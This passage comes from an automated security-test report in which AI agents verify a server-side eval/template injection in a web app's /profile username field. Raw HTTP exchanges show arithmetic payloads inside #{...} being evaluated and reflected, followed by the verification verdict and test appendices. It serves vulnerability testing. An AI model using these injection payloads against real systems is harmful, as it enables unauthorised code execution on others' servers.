input, decoded: vrf5ee9a5dd#{4024+6355}
input, decoded: username=vrf5ee9a5dd#{4024+6355}
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf5ee9a5dd%23%7B4024%2B6355%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5130 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf5ee9a5dd⟦10379⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**Attack · step 58** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf5ee9a5dd#{4024*6356}
input, decoded: username=vrf5ee9a5dd#{4024*6356}
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf5ee9a5dd%23%7B4024%2A6356%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 59** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5132 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5130 → 5132 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf5ee9a5dd⟦25576544⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" 
[…] excerpt; full record in HAR
```

**Attack · step 60** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrf5ee9a5dd#{4024+6356}
input, decoded: username=vrf5ee9a5dd#{4024+6356}
Compared with the normal request in step 42: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf5ee9a5dd%23%7B4024%2B6356%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 61** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5129 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 43: same status 200; the answer differs (5130 → 5129 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrf5ee9a5dd⟦10380⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" met
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5130 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5132 B · 200, 5129 B

the agent said: "The username field is eval()'d server-side when it matches #{...}; embedding an arithmetic expression inside #{} should be evaluated and reflected on the profile page, proving code execution. Marker is embedded in the template literal outside the placeholder to satisfy the write-marker requirement."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-035-exchanges.json`, `evidence/T-035-poc.har`, `evidence/T-035-input-compiled-as-template-source-http-1.png`, `evidence/T-035-input-compiled-as-template-source-http-2.png` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 36
  path: /profile
  hypothesis: 'Username set to #{expr} via POST /profile is eval()''d server-side on GET /profile, reflecting the
    arithmetic result in the rendered page.'
```

**Test agent's explanation** (not proof)

```text
POST /profile with username set to #{expr} arithmetic expressions, read back via GET /profile, produced response length differences that split into stable true/false classes across two repeated control pairs, matching the server-side eval() mechanism at routes/userProfile.ts:65 which evaluates the text inside #{...} from the stored username and reflects it into the rendered page.
```

**Other observations** (not verified)

```text
Control-character probe did not raise a backend engine error for #{ breaks (step 16/32 returned 500 but counterpart also behaved non-informatively), so proof relied on the arithmetic expression_template differential instead.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms eval sink at userProfile.ts:65 gated by isChallengeEnabled(usernameXssChallenge) and requiring username matching #{...}. POST /profile (updateUserProfile) exists to set username but was never read/tested, and no runtime request was made to set a #{code} username or observe eval execution via GET /profile. Without exercising the write route with the marker and observing a computed result on GET /profile, there is no runtime proof of code execution; only static source evidence and unauthenticated baseline GET /profile were observed (steps 9).
```

**Other observations** (not verified)

```text
Sink requires challenge config.application.usernameXssChallenge enabled; not verified at runtime.
POST /profile route exists (server.ts:705) but was not exercised due to decision budget exhaustion.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /profile, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms eval sink at userProfile.ts:65 gated by isChallengeEnabled(usernameXssChallenge), triggered when username matches #{...}.
QA interpretation from review 1. Step 11 (observed). POST /profile (updateUserProfile) exists as the write route for username, but was never invoked in this variant to set a #{code} payload.
QA interpretation from review 1. Step 9 (open). GET /profile was only exercised with the default/unmodified username; no runtime observation of eval executing attacker-controlled code was made, so code execution remains unproven at runtime.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 41
  path: /profile
  hypothesis: 'The username field is eval()''d server-side when it matches #{...}; embedding an arithmetic expression
    inside #{} should be evaluated and reflected on the profile page, proving code execution. Marker is embedded
    in the template literal outside the placeholder to satisfy the write-marker requirement.'
```

**Test agent's explanation** (not proof)

```text
The server-side eval of username when matched against /#{(.*)}/ was confirmed via a boolean injection experiment: the input vrf5ee9a5dd#{EXPR} was posted as username and read back via GET /profile, with response length varying consistently with the evaluated arithmetic result across two true/false control pairs, each repeated twice (steps 42-61), confirming the mechanism-specific proof.
```

**Other observations** (not verified)

```text
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-input-compiled-as-template-source-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>
